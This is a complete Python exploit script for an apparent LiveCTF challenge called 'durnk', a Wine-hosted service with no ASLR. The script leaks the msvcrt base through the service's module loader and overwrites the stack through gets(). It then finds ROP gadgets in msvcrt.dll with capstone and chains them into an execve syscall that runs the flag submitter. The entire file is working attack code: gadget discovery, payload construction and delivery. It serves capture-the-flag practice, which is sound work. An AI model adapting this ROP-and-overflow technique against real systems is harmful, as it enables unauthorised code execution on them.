#!/usr/bin/env python3
# CI exploit for durnk (Wine, no-ASLR). The service lets us LoadLibraryA +
# GetProcAddress + call any function with one argument. LoadLibraryA leaks the
# real msvcrt base (the module handle). We call gets(stack) to overwrite the
# stack with a ROP chain built from msvcrt gadgets, performing a Linux
# execve("./submitter",...) so the LiveCTF submitter prints the flag.
#
# Gadget offsets are derived from the handout msvcrt.dll (not hardcoded), and
# the msvcrt base is taken from the leak. Only the no-ASLR Wine stack address is
# a fixed constant for this pinned image.
import struct
import sys
import time

from capstone import Cs, CS_ARCH_X86, CS_MODE_64
from pwn import remote

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 31337

STACK_WRITE = 0x7FFFFE2FFEE0  # gets() target = main's saved-rbp slot (no-ASLR Wine 10.0)

# --- derive gadget RVAs from the handout msvcrt.dll -------------------------
DLL = open("/handout/handout/msvcrt.dll", "rb").read()
pe = DLL.index(b"PE\0\0")
coff = pe + 4
nsec = struct.unpack_from("<H", DLL, coff + 2)[0]
optsz = struct.unpack_from("<H", DLL, coff + 16)[0]
sb = coff + 20 + optsz
TEXT_VA = TEXT_RAW = TEXT_SZ = None
for i in range(nsec):
    o = sb + i * 40
    name = DLL[o:o + 8].rstrip(b"\0")
    va, = struct.unpack_from("<I", DLL, o + 12)   # VirtualAddress
    rawsize, rawptr = struct.unpack_from("<II", DLL, o + 16)  # SizeOfRawData, PointerToRawData
    if name == b".text":
        TEXT_VA, TEXT_RAW, TEXT_SZ = va, rawptr, rawsize
text = DLL[TEXT_RAW:TEXT_RAW + TEXT_SZ]
md = Cs(CS_ARCH_X86, CS_MODE_64)


def find_pop(reg, allow_mem=False):
    # Strict `pop reg ; ret` so the chain stays aligned. For rdx no such gadget
    # exists in msvcrt, so allow one extra instruction that only writes through
    # rax (e.g. `ror byte [rax-0x7d], 0xc4`); rax is pointed at writable stack.
    opc = {"rax": 0x58, "rdi": 0x5F, "rsi": 0x5E, "rdx": 0x5A}[reg]
    for i, b in enumerate(text):
        if b != opc:
            continue
        insns = list(md.disasm(text[i:i + 20], TEXT_VA + i))
        seq = []
        for x in insns[:4]:
            seq.append(x)
            if x.mnemonic == "ret":
                break
            if x.mnemonic in ("jmp", "call", "leave", "hlt") or x.mnemonic[0] == "j":
                seq = []
                break
        if len(seq) < 2 or seq[-1].mnemonic != "ret" or seq[-1].op_str:
            continue
        if seq[0].mnemonic != "pop" or seq[0].op_str != reg:
            continue
        middle = seq[1:-1]
        if not allow_mem:
            if middle:
                continue
        else:
            # only tolerate instructions that write solely through rax
            if any("[rax" not in ins.op_str for ins in middle):
                continue
        return TEXT_VA + i
    raise RuntimeError("gadget not found: pop " + reg)


def find_syscall():
    for i in range(len(text) - 1):
        if text[i] == 0x0F and text[i + 1] == 0x05:
            return TEXT_VA + i
    raise RuntimeError("no syscall")


POP_RAX = find_pop("rax")
POP_RDI = find_pop("rdi")
POP_RSI = find_pop("rsi")
POP_RDX = find_pop("rdx", allow_mem=True)  # pop rdx ; ror byte [rax-0x7d],0xc4 ; ret
SYSCALL = find_syscall()

# --- build and send the exploit --------------------------------------------
# Each connection cold-starts `xvfb-run wine`, so the first connects can race
# the service coming up. Retry until we see the welcome banner.
io = None
deadline = time.time() + 120
while time.time() < deadline:
    try:
        io = remote(HOST, PORT, timeout=20)
        if io.recvuntil(b"module loader", timeout=20):
            break
        io.close()
    except (EOFError, OSError):
        if io:
            io.close()
    time.sleep(3)
else:
    raise RuntimeError("service never became ready")


def call(module, func, arg):
    io.sendlineafter(b"Which module would you like to load?\r\n", module)
    io.recvuntil(b"Module handle: ")
    handle = int(io.recvuntil(b"\r\n", drop=True), 16)
    io.sendlineafter(b"What function do you want to call?\r\n", func)
    io.sendlineafter(b"What value do you want for the first argument?\r\n", str(arg).encode())
    return handle


# leak msvcrt base and arm gets() on the stack
base = call(b"msvcrt", b"gets", STACK_WRITE)
io.recvuntil(b"Alright, we're calling it!\r\n")


def g(off):
    return struct.pack("<Q", base + off)


chain = b"".join([
    struct.pack("<Q", 0),                 # saved rbp slot
    g(POP_RAX), struct.pack("<Q", STACK_WRITE),  # rax -> writable (harmless ror target)
    g(POP_RDX), struct.pack("<Q", 0),     # rdx = 0 (envp)
    g(POP_RAX), struct.pack("<Q", 0x3B),  # rax = execve
    g(POP_RDI), b"@FNAME@@",              # rdi = &"./submitter" (patched below)
    g(POP_RSI), struct.pack("<Q", 0),     # rsi = 0 (argv)
    g(SYSCALL),
])
fname_addr = STACK_WRITE + len(chain)
chain = chain.replace(b"@FNAME@@", struct.pack("<Q", fname_addr))
payload = chain + b"./submitter\x00"

time.sleep(1)
io.sendline(payload)
time.sleep(1)
io.sendline(b"")  # empty module path -> main breaks out and returns into the ROP

io.recvuntil(b"Flag: ")
print(io.recvline().decode(errors="replace"))
